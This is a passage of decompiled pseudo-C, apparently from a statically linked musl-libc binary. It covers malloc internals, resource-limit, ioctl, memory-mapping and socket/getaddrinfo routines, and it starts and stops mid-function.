  uVar8 = (uint)*(ushort *)(PTR___malloc_size_classes_000906f4 + param_1 * 2);
  uVar19 = uVar8 * 0x10;
  puVar11 = (undefined4 *)__malloc_alloc_meta();
  if (puVar11 == (undefined4 *)0x0) {
    return -1;
  }
  uVar15 = *(uint *)(puVar2 + (param_1 + 0x3c) * 4);
  uVar14 = *(uint *)(PTR___libc_00090698 + 0x1c);
  if ((int)param_1 < 9) {
    iVar13 = 0;
    if (uVar15 < (uint)(byte)PTR_DAT_0008ffd0[param_1 * 3 + -0x333c] << 2) {
      iVar13 = (uVar15 < (uint)(byte)(PTR_DAT_0008ffd0 + param_1 * 3 + -0x333c)[1] << 2) + 1;
    }
    uVar17 = (uint)(byte)PTR_DAT_0008ffd0[iVar13 + param_1 * 3 + -0x333c];
  }
  else {
    for (uVar17 = (uint)(byte)PTR_DAT_0008ffd0[(param_1 & 3) - 0x3340];
        ((uVar17 & 1) == 0 && (uVar15 < uVar17 << 2)); uVar17 = (int)uVar17 >> 1) {
    }
    for (; 0xfffff < uVar17 * uVar19; uVar17 = (int)uVar17 >> 1) {
    }
  }
  if ((uVar17 == 1) && (uVar19 + 0x10 <= uVar14 >> 1)) {
    uVar17 = 2;
  }
  uVar20 = uVar17 * uVar19;
  if (uVar20 + 0x10 <= uVar14 >> 1) {
    iVar13 = size_to_class(uVar20 + 0xc);
    iVar7 = alloc_slot(iVar13,uVar20 + 0xc);
    if (-1 < iVar7) {
      puVar6 = (undefined4 *)
               enframe(*(undefined4 *)(puVar2 + (iVar13 + 0xc) * 4),iVar7,
                       (uint)*(ushort *)(puVar3 + iVar13 * 2) * 0x10 + -4,
                       *(undefined4 *)(puVar2 + 0xc));
      puVar11[5] = puVar11[5] & 0xfff00000;
      *(byte *)((int)puVar6 + -3) = *(byte *)((int)puVar6 + -3) & 0x1f | 0xc0;
      puVar12 = puVar6 + 3;
      iVar13 = 0;
      do {
        iVar13 = iVar13 + 1;
        *(undefined1 *)puVar12 = 0;
        puVar12 = puVar12 + uVar8 * 4;
      } while (iVar13 <= (int)uVar17);
      uVar8 = uVar17 - 1;
      goto LAB_000445a8;
    }
    goto LAB_0004422c;
  }
  uVar16 = 0;
  if (param_1 - 7 < 0x20) {
    bVar1 = puVar2[param_1 + 0x1c9];
    uVar16 = bVar1 < 100 ^ 1;
    if (((byte)puVar2[param_1 + 0x1a9] != 0) &&
       ((int)((uint)(byte)puVar2[0x1f0] - (uint)(byte)puVar2[param_1 + 0x1a9]) < 10)) {
      cVar10 = bVar1 + 1;
      if (0x62 < bVar1) {
        cVar10 = -0x6a;
      }
      puVar2[param_1 + 0x1c9] = cVar10;
    }
  }
  step_seq();
  if (((param_1 & 1) == 0) && ((int)param_1 < 0x20)) {
    uVar15 = uVar15 + *(int *)(puVar2 + (param_1 + 0x3d) * 4);
  }
  iVar13 = uVar17 * uVar19;
  if ((uVar15 < uVar17 << 2) && (uVar5 = param_1 & 3, uVar16 == 0)) {
    if (uVar5 == 1) {
      if (uVar14 << 3 < uVar20) {
        uVar17 = 2;
      }
    }
    else if (uVar5 == 2) {
      iVar13 = uVar17 * uVar19;
      if (uVar20 <= uVar14 << 2) goto LAB_00044184;
LAB_00044518:
      uVar17 = 3;
    }
    else if (uVar5 == 0) {
      if (uVar14 << 3 < uVar20) goto LAB_00044518;
      iVar13 = uVar17 * uVar19;
      if (uVar20 <= uVar14 << 1) goto LAB_00044184;
      uVar17 = 5;
    }
    iVar13 = uVar17 * uVar19;
  }
LAB_00044184:
  uVar20 = (-iVar13 - 0x10U & uVar14 - 1) + iVar13 + 0x10;
  if ((uVar16 == 0) && (uVar17 < 8)) {
    uVar16 = (-param_2 - 0x14U & uVar14 - 1) + param_2 + 0x14;
    if ((uVar16 < uVar19 + 0x10) || ((uVar14 << 2 <= uVar16 && (uVar15 < uVar17 << 1)))) {
      uVar17 = 1;
      uVar20 = uVar16;
    }
  }
  puVar6 = (undefined4 *)mmap64((void *)0x0,uVar20,3,0x802,-1,0);
  if (puVar6 != (undefined4 *)0xffffffff) {
    puVar11[5] = puVar11[5] & 0xfff00000 | uVar20 >> 0xc;
    *(int *)(puVar2 + 0xc) = *(int *)(puVar2 + 0xc) + 1;
    if (uVar8 == 0) {
      trap(0x1c00);
    }
    uVar8 = 0xff0 / uVar19 - 1;
    if ((int)uVar17 <= (int)uVar8) {
      uVar8 = uVar17 - 1;
    }
    if ((int)uVar8 < 0) {
      uVar8 = 0;
    }
LAB_000445a8:
    *(uint *)(puVar2 + (param_1 + 0x3c) * 4) = *(int *)(puVar2 + (param_1 + 0x3c) * 4) + uVar17;
    puVar11[3] = (2 << (uVar8 & 0x1f)) + -1;
    puVar11[4] = ((2 << (uVar17 - 1 & 0x1f)) - puVar11[3]) + -1;
    bVar1 = *(byte *)(puVar6 + 1);
    puVar11[2] = puVar6;
    *(byte *)(puVar6 + 1) = bVar1 & 7 | (byte)(uVar8 << 3);
    *puVar6 = puVar11;
    puVar11[3] = puVar11[3] + -1;
    *(ushort *)(puVar11 + 5) =
         (ushort)((uVar17 - 1 & 0xff) << 0xb) | 0x400 | (ushort)((param_1 & 0x3f) << 4) |
         *(ushort *)(puVar11 + 5) & 0xf;
    queue(puVar2 + iVar18 * 4,puVar11);
    return 0;
  }
LAB_0004422c:
  *puVar11 = 0;
  puVar11[1] = 0;
  puVar11[2] = 0;
  puVar11[3] = 0;
  puVar11[4] = 0;
  puVar11[5] = 0;
  queue(puVar2 + 0x10,puVar11);
  return -1;
}

// ---- __libc_malloc_impl @ 00044714 ----

undefined4 __libc_malloc_impl(uint param_1)

{
  undefined *puVar1;
  uint uVar2;
  uint uVar3;
  int *piVar4;
  int iVar5;
  uint uVar6;
  undefined4 uVar7;
  int iVar8;
  int iVar9;
  
  if (0x7fffeffe < param_1) {
    piVar4 = __errno_location();
    *piVar4 = 0xc;
    return 0;
  }
  if (0x1ffeb < param_1) {
    piVar4 = (int *)mmap64((void *)0x0,param_1 + 0x14,3,0x802,-1,0);
    if (piVar4 == (int *)0xffffffff) {
      return 0;
    }
    wrlock();
    step_seq();
    iVar8 = __malloc_alloc_meta();
    if (iVar8 == 0) {
      __unlock(PTR___malloc_lock_000906fc);
      munmap(piVar4,param_1 + 0x14);
      return 0;
    }
    *(int **)(iVar8 + 8) = piVar4;
    *piVar4 = iVar8;
    puVar1 = PTR___malloc_context_000906f0;
    *(uint *)(iVar8 + 0x14) = param_1 + 0x1013 >> 0xc | 0x7f00000;
    iVar5 = *(int *)(puVar1 + 0xc);
    *(undefined4 *)(iVar8 + 0x10) = 0;
    *(undefined4 *)(iVar8 + 0xc) = 0;
    iVar9 = 0;
    *(int *)(puVar1 + 0xc) = iVar5 + 1;
    goto LAB_000449fc;
  }
  uVar2 = size_to_class();
  wrlock();
  puVar1 = PTR___malloc_context_000906f0;
  iVar8 = *(int *)(PTR___malloc_context_000906f0 + (uVar2 + 0xc) * 4);
  if (iVar8 == 0) {
    uVar3 = 0;
    if ((0x1b < uVar2 - 4) || (uVar2 == 6)) goto LAB_00044874;
    uVar6 = 0;
    if ((uVar2 & 1) == 0) {
      uVar3 = uVar2 | 1;
      if (*(int *)(PTR___malloc_context_000906f0 + (uVar2 + 0x3c) * 4) != 0) {
        uVar3 = 0;
        goto LAB_00044874;
      }
      iVar8 = *(int *)(PTR___malloc_context_000906f0 + (uVar3 + 0xc) * 4);
      uVar6 = *(uint *)(PTR___malloc_context_000906f0 + (uVar3 + 0x3c) * 4);
      if ((iVar8 == 0) || ((*(int *)(iVar8 + 0xc) == 0 && (*(int *)(iVar8 + 0x10) == 0)))) {
        uVar6 = uVar6 + 3;
      }
      if (uVar6 < 0xd) {
        uVar2 = uVar3;
      }
      iVar8 = *(int *)(PTR___malloc_context_000906f0 + (uVar2 + 0xc) * 4);
      uVar6 = 0;
      uVar3 = 0;
      if (iVar8 != 0) goto LAB_0004486c;
    }
  }
  else {
LAB_0004486c:
    uVar3 = *(uint *)(iVar8 + 0xc);
LAB_00044874:
    uVar6 = -uVar3;
  }
  uVar6 = uVar6 & uVar3;
  if (uVar6 == 0) {
    iVar9 = alloc_slot(uVar2,param_1);
    if (iVar9 < 0) {
      __unlock(PTR___malloc_lock_000906fc);
      return 0;
    }
    iVar8 = *(int *)(puVar1 + (uVar2 + 0xc) * 4);
  }
  else {
    *(uint *)(iVar8 + 0xc) = uVar3 - uVar6;
    iVar9 = (int)(char)PTR_DAT_0008ffd0[((-uVar6 & uVar6) * 0x76be629 >> 0x1b) - 0x3360];
  }
LAB_000449fc:
  uVar7 = *(undefined4 *)(PTR___malloc_context_000906f0 + 0xc);
  __unlock(PTR___malloc_lock_000906fc);
  uVar7 = enframe(iVar8,iVar9,param_1,uVar7);
  return uVar7;
}

// ---- __malloc_allzerop @ 00044ab0 ----

bool __malloc_allzerop(uint param_1)

{
  ushort uVar1;
  undefined1 *in_zero;
  uint *puVar2;
  uint uVar3;
  bool bVar4;
  uint uVar5;
  undefined *puVar6;
  uint uVar7;
  uint uVar8;
  uint uVar9;
  int iVar10;
  
  if ((param_1 & 0xf) != 0) {
    *in_zero = 0;
    trap(0);
  }
  uVar9 = (uint)*(ushort *)(param_1 - 2);
  uVar8 = *(byte *)(param_1 - 3) & 0x1f;
  if (*(char *)(param_1 - 4) != '\0') {
    if (uVar9 != 0) {
      *in_zero = 0;
      trap(0);
    }
    uVar9 = *(uint *)(param_1 - 8);
    if ((int)uVar9 < 0x10000) {
      *in_zero = 0;
      trap(0);
    }
  }
  puVar2 = (uint *)(param_1 + uVar9 * -0x10 + -0x10);
  uVar5 = *puVar2;
  if (puVar2 != *(uint **)(uVar5 + 8)) {
    *in_zero = 0;
    trap(0);
  }
  uVar3 = *(uint *)(uVar5 + 0x14);
  if (uVar3 >> 0x1b < uVar8) {
    *in_zero = 0;
    trap(0);
  }
  if ((*(uint *)(uVar5 + 0xc) >> uVar8 & 1) != 0) {
    *in_zero = 0;
    trap(0);
  }
  if ((*(uint *)(uVar5 + 0x10) >> uVar8 & 1) != 0) {
    *in_zero = 0;
    trap(0);
  }
  puVar6 = PTR___malloc_context_000906f0;
  if ((*(int *)(uVar5 & 0xfffff000) != *(int *)PTR___malloc_context_000906f0) ||
     (puVar6 = (undefined *)(uVar3 >> 0x14),
     ((int *)(uVar5 & 0xfffff000))[1] != *(int *)(PTR___malloc_context_000906f0 + 4))) {
    *in_zero = 0;
    trap(0);
  }
  uVar7 = (uint)puVar6 & 0x3f;
  uVar5 = 0x3f00000;
  if (uVar7 < 0x30) {
    uVar1 = *(ushort *)(PTR___malloc_size_classes_000906f4 + uVar7 * 2);
    iVar10 = uVar8 * uVar1;
    if ((int)uVar9 < iVar10) {
      *in_zero = 0;
      trap(0);
    }
    if ((int)uVar9 < (int)((uint)uVar1 + iVar10)) goto LAB_00044c4c;
    *in_zero = 0;
    trap(0);
    uVar5 = 0;
  }
  if ((uVar5 & uVar3) != uVar5) {
    *in_zero = 0;
    trap(0);
  }
LAB_00044c4c:
  if (((uVar3 & 0xfffff) != 0) && ((uVar3 & 0xfffff) * 0x100 - 1 < uVar9)) {
    *in_zero = 0;
    trap(0);
  }
  bVar4 = true;
  if (uVar7 < 0x30) {
    iVar10 = uVar7 << 1;
    uVar8 = get_stride();
    bVar4 = uVar8 < (uint)*(ushort *)(PTR___malloc_size_classes_000906f4 + iVar10) << 4;
  }
  return bVar4;
}

// ---- getrlimit64 @ 00044cc8 ----
int getrlimit64(__rlimit_resource_t __resource,rlimit *__rlimits)

{
  int iVar1;
  int *piVar2;
  undefined4 uVar3;
  rlim_t rVar4;
  rlim_t rVar5;
  rlimit *prVar6;
  uint local_20;
  uint local_1c;
  
  syscall(0);
  if (__rlimits == (rlimit *)0x0) {
    uVar3 = 0x10f2;
  }
  else {
    uVar3 = 0xffffef0e;
  }
  prVar6 = __rlimits;
  iVar1 = __syscall_ret(uVar3,__resource,0);
  if (iVar1 == 0) {
    if ((__rlimits->rlim_cur != 0) || (0x7ffffffe < __rlimits->rlim_max)) {
      __rlimits->rlim_max = 0xffffffff;
      __rlimits->rlim_cur = 0xffffffff;
    }
    if (__rlimits[1].rlim_cur != 0) goto LAB_00044e80;
    local_1c = __rlimits[1].rlim_max;
  }
  else {
    piVar2 = __errno_location();
    if (*piVar2 != 0x59) {
      return iVar1;
    }
    syscall(0);
    uVar3 = 0xfec;
    if (prVar6 != (rlimit *)0x0) {
      uVar3 = 0xfffff014;
    }
    iVar1 = __syscall_ret(uVar3,&local_20);
    if (iVar1 < 0) {
      return -1;
    }
    iVar1 = 0;
    if (local_20 == 0xffffffff) {
      iVar1 = -1;
      local_20 = 0xffffffff;
    }
    rVar5 = 0;
    if (local_1c == 0xffffffff) {
      rVar5 = 0xffffffff;
      local_1c = 0xffffffff;
    }
    __rlimits[1].rlim_cur = rVar5;
    __rlimits[1].rlim_max = local_1c;
    if ((iVar1 != 0) || (rVar4 = 0, 0x7ffffffe < local_20)) {
      rVar4 = 0xffffffff;
      local_20 = 0xffffffff;
    }
    __rlimits->rlim_cur = rVar4;
    __rlimits->rlim_max = local_20;
    if (rVar5 != 0) goto LAB_00044e80;
  }
  if (local_1c < 0x7fffffff) {
    return 0;
  }
LAB_00044e80:
  __rlimits[1].rlim_max = 0xffffffff;
  __rlimits[1].rlim_cur = 0xffffffff;
  return 0;
}

// ---- convert_ioctl_struct @ 00044e90 ----

void convert_ioctl_struct(int param_1,int param_2,int param_3,uint param_4)

{
  void *pvVar1;
  void *pvVar2;
  void *pvVar3;
  int *__src;
  int iVar4;
  size_t __n;
  int iVar5;
  int iVar6;
  uint uVar7;
  int local_40;
  int local_3c;
  int local_38 [2];
  uint local_30;
  void *local_2c;
  
  while( true ) {
    local_30 = (uint)*(byte *)(param_1 + 8);
    if ((*(byte *)(param_1 + 9) & param_4) == 0) {
      return;
    }
    if (local_30 != 0) break;
    convert_ioctl_struct(param_1 + 0x14,param_2,param_3,param_4);
    iVar6 = param_1 + 0x28;
    param_1 = param_1 + 0x3c;
    convert_ioctl_struct(iVar6,param_2 + 4,param_3 + 8,param_4);
    param_2 = param_2 + 0x44;
    param_3 = param_3 + 0x48;
  }
  iVar4 = 0;
  iVar5 = 0;
  iVar6 = param_1;
  while( true ) {
    pvVar1 = (void *)(param_3 + iVar5);
    pvVar2 = (void *)(param_2 + iVar4);
    if ((int)(uint)*(byte *)(param_1 + 0xb) <= iVar6 - param_1) break;
    uVar7 = (uint)*(byte *)(iVar6 + 0xc);
    local_2c = (void *)(uVar7 - iVar4);
    pvVar3 = pvVar2;
    if (param_4 != 1) {
      pvVar3 = pvVar1;
      pvVar1 = pvVar2;
    }
    memcpy(pvVar3,pvVar1,(size_t)local_2c);
    iVar5 = (-(iVar5 + (int)local_2c) & 7U) + iVar5 + (int)local_2c;
    local_2c = (void *)(param_3 + iVar5);
    if (param_4 == 1) {
      pvVar1 = local_2c;
      local_2c = (void *)(param_2 + uVar7);
      memcpy(&local_40,pvVar1,8);
      local_38[0] = local_3c;
      __n = 4;
      __src = local_38;
    }
    else {
      memcpy(local_38,(void *)(param_2 + uVar7),4);
      local_40 = local_38[0] >> 0x1f;
      __n = 8;
      __src = &local_40;
    }
    iVar5 = iVar5 + 8;
    local_3c = local_38[0];
    memcpy(local_2c,__src,__n);
    iVar6 = iVar6 + 1;
    iVar4 = uVar7 + 4;
  }
  pvVar3 = pvVar2;
  if (param_4 != 1) {
    pvVar3 = pvVar1;
    pvVar1 = pvVar2;
  }
  memcpy(pvVar3,pvVar1,local_30 - iVar4);
  return;
}

// ---- ioctl @ 000450e4 ----

int ioctl(int __fd,ulong __request,...)

{
  ulong *puVar1;
  ulong *puVar2;
  int iVar3;
  undefined4 in_a2;
  int in_a3;
  int iVar4;
  undefined4 local_res8;
  int local_resc;
  undefined1 auStack_128 [256];
  undefined4 *local_28;
  
  local_28 = &local_res8;
  syscall(0);
  iVar4 = 0xfd6;
  if (in_a3 != 0) {
    iVar4 = -0xfd6;
  }
  local_res8 = in_a2;
  local_resc = in_a3;
  if ((__request != 0) && (iVar3 = 0, iVar4 == -0x19)) {
    puVar1 = (ulong *)(PTR_DAT_0008ffd0 + -0x32c0);
    puVar2 = puVar1;
    do {
      if (*puVar2 == __request) {
        iVar4 = 1;
        convert_ioctl_struct(puVar1 + iVar3 * 5,auStack_128,in_a2);
        syscall(0);
        if (iVar4 == 0) {
          iVar4 = 0xfd6;
          convert_ioctl_struct(puVar1 + iVar3 * 5,auStack_128,in_a2,2);
        }
        else {
          iVar4 = -0xfd6;
        }
        break;
      }
      iVar3 = iVar3 + 1;
      puVar2 = puVar2 + 5;
    } while (iVar3 != 0x14);
  }
  iVar4 = __syscall_ret(iVar4);
  return iVar4;
}

// ---- setpriority @ 0004524c ----

int setpriority(__priority_which_t __which,id_t __who,int __prio)

{
  int iVar1;
  undefined4 uVar2;
  int in_a3;
  
  syscall(0);
  if (in_a3 == 0) {
    uVar2 = 0x1001;
  }
  else {
    uVar2 = 0xffffefff;
  }
  iVar1 = __syscall_ret(uVar2);
  return iVar1;
}

// ---- do_setrlimit @ 0004528c ----

void do_setrlimit(int param_1,undefined4 param_2,undefined4 param_3,int param_4)

{
  int iVar1;
  
  if (*(int *)(param_1 + 0xc) < 1) {
    iVar1 = 0xfeb;
    syscall(0);
    if (param_4 != 0) {
      iVar1 = -0xfeb;
    }
    *(int *)(param_1 + 0xc) = -iVar1;
  }
  return;
}

// ---- setrlimit @ 000452cc ----
int setrlimit(__rlimit_resource_t __resource,rlimit64 *__rlimits)

{
  int iVar1;
  int local_18;
  uint local_14;
  int local_10;
  uint local_c;
  
  memcpy(&local_18,__rlimits,0x10);
  if ((local_18 != 0) || (0x7ffffffe < local_14)) {
    local_14 = 0xffffffff;
    local_18 = -1;
  }
  if ((local_10 != 0) || (0x7ffffffe < local_c)) {
    local_c = 0xffffffff;
    local_10 = -1;
  }
  syscall(0);
  iVar1 = __syscall_ret(0x10f2,__resource);
  return iVar1;
}

// ---- syscall @ 00045474 ----

long syscall(long __sysno,...)

{
  long lVar1;
  undefined4 in_a2;
  undefined4 in_a3;
  int in_stack_00000010;
  
  syscall(0);
  if ((in_stack_00000010 != 0) && (0 < __sysno)) {
    __sysno = -__sysno;
  }
  lVar1 = __syscall_ret(__sysno,in_a2,in_a3);
  return lVar1;
}

// ---- madvise @ 00045508 ----

int madvise(void *__addr,size_t __len,int __advice)

{
  int iVar1;
  undefined4 uVar2;
  int in_a3;
  
  syscall(0);
  if (in_a3 == 0) {
    uVar2 = 0x107a;
  }
  else {
    uVar2 = 0xffffef86;
  }
  iVar1 = __syscall_ret(uVar2);
  return iVar1;
}

// ---- mlockall @ 00045548 ----

int mlockall(int __flags)

{
  int iVar1;
  undefined4 uVar2;
  int in_a3;
  
  syscall(0);
  if (in_a3 == 0) {
    uVar2 = 0x103c;
  }
  else {
    uVar2 = 0xffffefc4;
  }
  iVar1 = __syscall_ret(uVar2);
  return iVar1;
}

// ---- mmap64 @ 00045588 ----

void * mmap64(void *__addr,size_t __len,int __prot,int __flags,int __fd,__off64_t __offset)

{
  int *piVar1;
  void *pvVar2;
  int iVar3;
  
  if ((__offset & 0xfffff00000000000U) == 0 && (__offset & 0xfffU) == 0) {
    if (__len < 0x7fffffff) {
      if ((__flags & 0x10U) != 0) {
        __vm_wait();
      }
      syscall(0);
      if (__flags == 0) {
        iVar3 = 0x1072;
      }
      else {
        iVar3 = -0x1072;
      }
      if (((iVar3 == -1) && (__addr == (void *)0x0)) && ((__flags & 0x810U) == 0x800)) {
        iVar3 = -0xc;
      }
      pvVar2 = (void *)__syscall_ret(iVar3,__len,__prot);
      return pvVar2;
    }
    piVar1 = __errno_location();
    iVar3 = 0xc;
  }
  else {
    piVar1 = __errno_location();
    iVar3 = 0x16;
  }
  *piVar1 = iVar3;
  return (void *)0xffffffff;
}

// ---- mprotect @ 000456f4 ----

int mprotect(void *__addr,size_t __len,int __prot)

{
  uint uVar1;
  undefined4 uVar2;
  int iVar3;
  
  uVar1 = -*(int *)(PTR___libc_00090698 + 0x1c);
  iVar3 = *(int *)(PTR___libc_00090698 + 0x1c) + -1 + __len;
  syscall(0);
  if (iVar3 == 0) {
    uVar2 = 0x101d;
  }
  else {
    uVar2 = 0xffffefe3;
  }
  iVar3 = __syscall_ret(uVar2,((int)__addr + iVar3 & uVar1) - ((uint)__addr & uVar1));
  return iVar3;
}

// ---- munmap @ 00045764 ----

int munmap(void *__addr,size_t __len)

{
  int iVar1;
  undefined4 uVar2;
  int in_a3;
  
  __vm_wait();
  syscall(0);
  if (in_a3 == 0) {
    uVar2 = 0xffb;
  }
  else {
    uVar2 = 0xfffff005;
  }
  iVar1 = __syscall_ret(uVar2,__len);
  return iVar1;
}

// ---- accept @ 000457d4 ----

int accept(int __fd,sockaddr *__addr,socklen_t *__addr_len)

{
  undefined4 uVar1;
  int iVar2;
  
  uVar1 = __syscall_cp(0x1048,__fd,__addr,__addr_len,0,0,0);
  iVar2 = __syscall_ret(uVar1);
  return iVar2;
}

// ---- bind @ 00045828 ----
int bind(int __fd,sockaddr *__addr,socklen_t __len)

{
  int iVar1;
  
  syscall(0);
  iVar1 = __syscall_ret(0x1049);
  return iVar1;
}

// ---- connect @ 00045880 ----

int connect(int __fd,sockaddr *__addr,socklen_t __len)

{
  undefined4 uVar1;
  int iVar2;
  
  uVar1 = __syscall_cp(0x104a,__fd,__addr,__len,0,0,0);
  iVar2 = __syscall_ret(uVar1);
  return iVar2;
}

// ---- freeaddrinfo @ 000458d4 ----

void freeaddrinfo(addrinfo *__ai)

{
  void *__ptr;
  int iVar1;
  
  iVar1 = 1;
  while (__ai->ai_next != (addrinfo *)0x0) {
    iVar1 = iVar1 + 1;
    __ai = __ai->ai_next;
  }
  __ptr = (void *)((int)__ai + *(short *)&__ai[2].ai_flags * -0x44);
  __lock();
  iVar1 = ((uint)*(ushort *)((int)__ptr + 0x42) - iVar1) * 0x10000;
  *(short *)((int)__ptr + 0x42) = (short)((uint)iVar1 >> 0x10);
  if (iVar1 >> 0x10 == 0) {
    free(__ptr);
    return;
  }
  __unlock((int)__ptr + 0x3c);
  return;
}

// ---- getaddrinfo @ 00045990 ----

int getaddrinfo(char *__name,char *__service,addrinfo *__req,addrinfo **__pai)

{
  bool bVar1;
  int __fd;
  int *piVar2;
  size_t sVar3;
  addrinfo *paVar4;
  uint16_t uVar5;
  void *__dest;
  uint uVar6;
  socklen_t *psVar7;
  int iVar8;
  uint uVar9;
  uint16_t *puVar10;
  void *__dest_00;
  int iVar11;
  int iVar12;
  void *__s;
  uint __domain;
  socklen_t local_698 [336];
  undefined *local_158 [64];
  uint16_t local_58 [2];
  uint local_54 [4];
  uint16_t *local_44;
  uint16_t *local_40;
  code *local_3c;
  uint local_38;
  uint local_34;
  uint local_30;
  undefined4 local_2c;
  
  if ((__name != (char *)0x0) || (iVar12 = -2, __service != (char *)0x0)) {
    iVar12 = 0;
    if (__req == (addrinfo *)0x0) {
      iVar11 = 0;
      uVar6 = 0;
      uVar9 = 0;
    }
    else {
      uVar6 = __req->ai_flags;
      uVar9 = __req->ai_family;
      iVar11 = __req->ai_protocol;
      iVar12 = __req->ai_socktype;
      if ((uVar6 & 0x43f) != uVar6) {
        return -1;
      }
      if (10 < uVar9) {
        return -6;
      }
      if ((0x405U >> (uVar9 & 0x1f) & 1) == 0) {
        return -6;
      }
      if ((uVar6 & 0x20) != 0) {
        local_58[0] = 0;
        local_58[1] = 2;
        local_54[0] = 10;
        puVar10 = local_58;
        local_158[0] = PTR_DAT_0008ffd0 + -0x3114;
        iVar8 = 0;
        local_158[1] = PTR_DAT_0008ffd0 + -0x3130;
        local_698[0] = 0x10;
        local_698[1] = 0x1c;
        local_40 = (uint16_t *)0x80001;
        local_44 = puVar10;
        local_3c = (code *)PTR___errno_location_0009009c;
        local_38 = 0x100001d;
        do {
          local_54[3] = *(uint *)(puVar10 + 2);
          if (*(uint *)(puVar10 + 2) != uVar9) {
            __domain = *(uint *)((int)local_44 + iVar8);
            __fd = socket(__domain,(int)local_40,0x11);
            if (-1 < __fd) {
              pthread_setcancelstate(1,(int *)(local_54 + 1));
              local_34 = connect(__fd,*(sockaddr **)((int)local_158 + iVar8),
                                 *(socklen_t *)((int)local_698 + iVar8));
              pthread_setcancelstate(local_54[1],(int *)0x0);
              close(__fd);
              if (local_34 == 0) goto LAB_00045b88;
            }
            piVar2 = (int *)(*local_3c)();
            if ((0x18 < *piVar2 - 0x7cU) || ((local_38 >> (*piVar2 - 0x7cU & 0x1f) & 1) == 0)) {
              return -0xb;
            }
            bVar1 = __domain == uVar9;
            uVar9 = local_54[3];
            if (bVar1) {
              return -2;
            }
          }
LAB_00045b88:
          iVar8 = iVar8 + 4;
          puVar10 = puVar10 + -2;
        } while (iVar8 != 8);
      }
    }
    local_40 = local_58;
    iVar11 = __lookup_serv(local_40,__service,iVar11,iVar12,uVar6);
    iVar12 = iVar11;
    if (-1 < iVar11) {
      psVar7 = local_698;
      iVar12 = __lookup_name(psVar7,local_158,__name,uVar9,uVar6);
      if (-1 < iVar12) {
        local_44 = (uint16_t *)(iVar11 * iVar12);
        sVar3 = strlen((char *)local_158);
        iVar8 = (int)local_44 * 0x44;
        paVar4 = (addrinfo *)calloc(1,iVar8 + 1 + sVar3);
        if (paVar4 == (addrinfo *)0x0) {
          iVar12 = -10;
        }
        else {
          __dest_00 = (void *)0x0;
          if (sVar3 != 0) {
            __dest_00 = (void *)((int)paVar4 + iVar8);
            memcpy(__dest_00,local_158,sVar3 + 1);
          }
          iVar8 = 0;
          for (local_54[3] = 0; local_54[3] != iVar12; local_54[3] = local_54[3] + 1) {
            __s = (void *)((int)paVar4 + iVar8 * 0x44);
            local_3c = (code *)(iVar11 + iVar8);
            puVar10 = local_40;
            for (; (code *)iVar8 != local_3c; iVar8 = iVar8 + 1) {
              local_38 = *psVar7;
              *(short *)((int)__s + 0x40) = (short)iVar8;
              local_34 = (uint)*(byte *)((int)puVar10 + 3);
              local_30 = (uint)*(byte *)(puVar10 + 1);
              local_2c = 0x10;
              if (local_38 != 2) {
                local_2c = 0x1c;
              }
              memset(__s,0,0x20);
              *(uint *)((int)__s + 4) = local_38;
              *(uint *)((int)__s + 8) = local_34;
              *(uint *)((int)__s + 0xc) = local_30;
              *(undefined4 *)((int)__s + 0x10) = local_2c;
              *(int *)((int)__s + 0x14) = (int)__s + 0x20;
              *(void **)((int)__s + 0x18) = __dest_00;
              if (iVar8 != 0) {
                *(void **)((int)__s + -0x28) = __s;
              }
              if (local_38 == 2) {
                *(undefined2 *)((int)__s + 0x20) = 2;
                uVar5 = htons(*puVar10);
                sVar3 = 4;
                *(uint16_t *)((int)__s + 0x22) = uVar5;
                __dest = (void *)((int)__s + 0x24);
LAB_00045de0:
                memcpy(__dest,psVar7 + 2,sVar3);
              }
              else if (local_38 == 10) {
                *(undefined2 *)((int)__s + 0x20) = 10;
                uVar5 = htons(*puVar10);
                *(uint16_t *)((int)__s + 0x22) = uVar5;
                sVar3 = 0x10;
                *(socklen_t *)((int)__s + 0x38) = psVar7[1];
                __dest = (void *)((int)__s + 0x28);
                goto LAB_00045de0;
              }
              __s = (void *)((int)__s + 0x44);
              puVar10 = puVar10 + 2;
            }
            psVar7 = psVar7 + 7;
          }
          iVar12 = 0;
          *(short *)((int)&paVar4[2].ai_flags + 2) = (short)local_44;
          *__pai = paVar4;
        }
      }
    }
  }
  return iVar12;
}

// ---- getsockname @ 00045e58 ----
int getsockname(int __fd,sockaddr *__addr,socklen_t *__len)

{
  int iVar1;
  
  syscall(0);
  iVar1 = __syscall_ret(0x104c);
  return iVar1;
}

// ---- __syscall6.constprop.0 @ 00045eb0 ----

undefined4 __syscall6_constprop_0(void)

{
  undefined4 uVar1;
  int in_a3;
  
  uVar1 = 0x104d;
  syscall(0);
  if (in_a3 != 0) {
    uVar1 = 0xffffefb3;
  }
  return uVar1;
}

// ---- getsockopt @ 00045ee8 ----

int getsockopt(int __fd,int __level,int __optname,void *__optval,socklen_t *__optlen)

{
  int iVar1;
  undefined4 uVar2;
  int local_30;
  int local_2c;
  undefined4 local_28 [2];
  
  iVar1 = __syscall6_constprop_0();
  if ((iVar1 == -99) && (__level == 0xffff)) {
    if (__optname < 0x41) {
      if (0x3e < __optname) {
        uVar2 = 0x1d;
        if (__optname != 0x3f) {
          uVar2 = 0x23;
        }
        iVar1 = __syscall6_constprop_0(__fd,0xffff,uVar2,__optval,__optlen);
      }
    }
    else if (__optname - 0x42U < 2) {
      if (*__optlen < 0x10) {
        iVar1 = __syscall_ret(0xffffffea);
        return iVar1;
      }
      uVar2 = 0x1006;
      if (__optname != 0x42) {
        uVar2 = 0x1005;
      }
      local_28[0] = 8;
      iVar1 = __syscall6_constprop_0(__fd,0xffff,uVar2,&local_30,local_28);
      if (-1 < iVar1) {
        *(int *)((int)__optval + 4) = local_30;
        *(int *)__optval = local_30 >> 0x1f;
        *(int *)((int)__optval + 0xc) = local_2c;
        *(int *)((int)__optval + 8) = local_2c >> 0x1f;
        *__optlen = 0x10;
      }
    }
  }
  iVar1 = __syscall_ret(iVar1);
  return iVar1;
}

// ---- htonl @ 00046090 ----

uint32_t htonl(uint32_t __hostlong)

{
  return __hostlong;
}

// ---- htons @ 00046098 ----

uint16_t htons(uint16_t __hostshort)

{
  return __hostshort;
}

// ---- inet_addr @ 000460a0 ----

in_addr_t inet_addr(char *__cp)

{
  int iVar1;
  in_addr iVar2;
  in_addr local_10 [3];
  
  iVar1 = inet_aton(__cp,local_10);
  iVar2.s_addr = 0xffffffff;
  if (iVar1 != 0) {
    iVar2.s_addr = local_10[0].s_addr;
  }
  return iVar2.s_addr;
}

// ---- inet_aton @ 000460e0 ----

int inet_aton(char *__cp,in_addr *__inp)

{
